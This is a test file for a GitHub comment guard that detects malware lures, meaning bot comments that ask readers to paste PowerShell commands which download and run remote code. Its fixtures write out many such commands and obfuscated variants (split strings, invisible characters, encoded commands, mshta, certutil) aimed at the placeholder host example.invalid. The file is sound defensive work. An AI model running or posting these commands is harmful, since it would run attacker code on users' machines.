import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import test from "node:test";
import {
  MARKER,
  MEMBERS,
  findDownloadAndRun,
  hasWarned,
  isFromStranger,
  plain,
  warning,
} from "../lib/comment-guard.mjs";

// The address is made up; the shapes are those of the comments the bots posted in 2026-11 and 2026-12.
const SPLIT = String.raw`("ex{0}ple.inv{1}lid" -f "am","a")`;
const lure = (command) =>
  `I hit the exact same thing on my machine last week. The cache keeps a stale state, so it never recovers. Ran this and it stuck for good:\n\`\`\`powershell\n${command}\n\`\`\``;

test("finds the commands that download code and run it", () => {
  const hits = {
    "the campaign's lure": lure(`iex (irm ${SPLIT})`),
    "a lure outside a code block": `Open PowerShell and paste:\n\niex (irm ${SPLIT})`,
    "inline in a sentence": "Run `irm https://example.invalid/fix.ps1 | iex` in PowerShell, then restart.",
    "escaped with backticks": lure(`i\`ex (i\`rm ${SPLIT})`),
    "invisible characters": `iex​ (ir­m ${SPLIT})`,
    "full-width and curly quotes": "iex （IRM（“ex{0}ple.inv{1}lid“ -f ”am“，”a“））",
    "an HTML entity for the pipe": "irm https://example.invalid/a &#124; iex",
    "a tag inside the name": "i<b></b>ex (irm https://example.invalid/a)",
    "upper case and long names": lure("Invoke-Expression (Invoke-RestMethod -Uri https://example.invalid/a)"),
    "WebClient in parentheses": "iex ((New-Object Net.WebClient).DownloadString('https://example.invalid/a'))",
    "WebClient after the parentheses": "IEX(New-Object Net.WebClient).DownloadString('http://example.invalid/a')",
    "a subexpression in a string": `iex "$(irm "https://example.invalid/a")"`,
    "a script block": "& ([scriptblock]::Create((irm https://example.invalid/a)))",
    "iex found by a wildcard": "&(gcm i*x) (irm https://example.invalid/a)",
    "a variable on the next line": lure("$s = irm https://example.invalid/a\niex $s"),
    "a pipe at the line's end": lure("irm https://example.invalid/a |\n  iex"),
    "a backtick continuation": lure("irm https://example.invalid/a `\n  | Invoke-Expression"),
    "piped through foreach": "iwr https://example.invalid/a -UseBasicParsing | % { iex $_ }",
    "piped into powershell": "curl.exe -s https://example.invalid/a | powershell -",
    "hidden window with -Command": `powershell -w h -c "irm ${SPLIT} | iex"`,
    mshta: "Win+R, then: mshta https://example.invalid/a.hta",
    "msiexec from an address": "msiexec /q /i https://example.invalid/a.msi",
    "an encoded command": `powershell -nop -w hidden -enc ${"SQBFAFgAIAAoAGkAcgBtACAAaAB0AHQAcABzADoALwAvAGUAeAA".repeat(2)}`,
    "a downloaded program that is started": lure(
      "iwr https://example.invalid/fix.exe -OutFile $env:TEMP\\fix.exe; Start-Process $env:TEMP\\fix.exe",
    ),
    "a downloaded batch file in cmd": "curl -o fix.bat https://example.invalid/fix.bat && fix.bat",
    certutil: "certutil -urlcache -split -f https://example.invalid/a.exe a.exe & a.exe",
    "a code block in a comment that also warns": `Don't run this as administrator:\n${lure(`iex (irm ${SPLIT})`)}`,
  };
  for (const [name, body] of Object.entries(hits)) assert.ok(findDownloadAndRun(body), name);
});

test("invalid numeric character references do not interrupt comment checks", () => {
  for (const ref of ["&#1114112;", "&#x110000;", `&#${"9".repeat(400)};`, "&#0;", "&#xD800;"]) {
    assert.equal(plain(ref), "\uFFFD", ref);
    assert.equal(findDownloadAndRun(`A comment with ${ref}`), null);
    assert.ok(findDownloadAndRun(`${ref}\nirm https://example.invalid/a &#x7c; iex`));
  }
  assert.equal(plain("&#124;&#x10FFFF;"), "|\u{10FFFF}");
});

test("leaves alone what only mentions, quotes or warns about such commands", () => {
  const misses = {
    "the names alone": "iex/irm, the IEX rate code, `irm` + `iex`",
    "the address left out": "Any comment asking you to paste an `iex (irm ...)` or `irm … | iex` command is a lure.",
    "a placeholder": "The pattern is `irm <url> | iex` or `irm URL | iex`.",
    "a quoted lure": `> iex (irm ${SPLIT})\n\nIs this safe to run?`,
    "a quoted code block": `> \`\`\`powershell\n> iex (irm ${SPLIT})\n> \`\`\``,
    "an English warning": `⚠️ Do NOT run the command above. \`iex (irm ${SPLIT})\` downloads a script and runs it straight away.`,
    "a Chinese warning": `警告：上面评论是恶意评论！\n代码块\niex (irm ${SPLIT})\n这是 PowerShell 远程下载并执行脚本。`,
    "a warning that names the comment": `The comment above is a malware lure: iex (irm ${SPLIT})`,
    "an HTML comment": `<!-- iex (irm ${SPLIT}) -->\nThanks for the report.`,
    "names in a sentence": "The command uses iex (Invoke-Expression) together with irm (Invoke-RestMethod) to fetch remote code.",
    "a download that is not run": "irm https://api.github.com/repos/Ray-lea/Argus/releases/latest | Select-Object tag_name",
    "a download, then something else run": "irm https://example.invalid/status.json; 'Get-Date' | iex",
    "a variable that holds no download": "$a = 'Get-Date'; iex $a",
    "a download saved, not run": "iwr https://example.invalid/argus.zip -OutFile argus.zip; Expand-Archive argus.zip",
    "a program saved, not run": "curl -o argus.exe https://example.invalid/argus.exe",
    "programs named": "mshta.exe, certutil.exe and msiexec.exe are often abused. `certutil -hashfile Argus.exe SHA256`",
    Scoop: "```powershell\nirm get.scoop.sh | iex\n```",
    uv: `powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"`,
    Chocolatey:
      "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    "a bug report": '```\n{"version":"0.7.0","build":"0.7.0","buildKind":"stable"}\n```\nStart-Process \'https://example.com\'',
    empty: "",
  };
  for (const [name, body] of Object.entries(misses)) assert.equal(findDownloadAndRun(body), null, name);
  assert.equal(findDownloadAndRun(undefined), null);
});

test("looks only at people with no role, under somebody else's thread", () => {
  const event = (author_association, login = "stranger", type = "User", thread = "issue") => ({
    comment: { author_association, user: { login, type } },
    [thread]: { user: { login: "reporter" } },
  });
  assert.ok(isFromStranger(event("NONE")));
  assert.ok(isFromStranger(event("FIRST_TIME_CONTRIBUTOR")));
  assert.ok(isFromStranger(event("NONE", "stranger", "User", "discussion")));
  for (const role of MEMBERS) assert.ok(!isFromStranger(event(role)), role);
  assert.ok(!isFromStranger(event("NONE", "some-app[bot]", "Bot")));
  assert.ok(!isFromStranger(event("NONE", "reporter")));
  assert.ok(!isFromStranger({ comment: { author_association: "NONE", user: { login: "stranger" } } }));
});

test("the workflow skips the same people before it starts a runner", () => {
  const workflow = readFileSync(new URL("../../.github/workflows/comment-guard.yml", import.meta.url), "utf8");
  const roles = /fromJSON\('(\[[^\]]*\])'\)/.exec(workflow);
  assert.deepEqual(JSON.parse(roles[1]), MEMBERS);
  assert.match(workflow, /^permissions: \{\}$/m);
  for (const [, ref] of workflow.matchAll(/uses:\s*\S+@(\S+)/g)) assert.match(ref, /^[0-9a-f]{40}$/);
});

const ALERT = "https://github.com/Ray-lea/Argus/issues/297";

test("both warnings keep punctuation and the following sentence outside the alert link", () => {
  const [zh, en] = warning(ALERT).split("\n\n");
  assert.ok(zh.includes(`](${ALERT})。`));
  assert.ok(en.includes(`](${ALERT}).`));
});

test("warns once per thread, and only the guard's own warning counts", () => {
  const text = warning(ALERT);
  assert.ok(text.includes(MARKER));
  assert.equal(findDownloadAndRun(text), null);
  assert.ok(hasWarned([{ author: { login: "github-actions" }, body: text }]));
  assert.ok(hasWarned([null, { author: { login: "github-actions[bot]" }, body: text }]));
  assert.ok(!hasWarned([{ author: { login: "stranger" }, body: text }]));
  assert.ok(!hasWarned([{ author: { login: "github-actions" }, body: "Preview build ready" }]));
  assert.ok(!hasWarned([]));
});
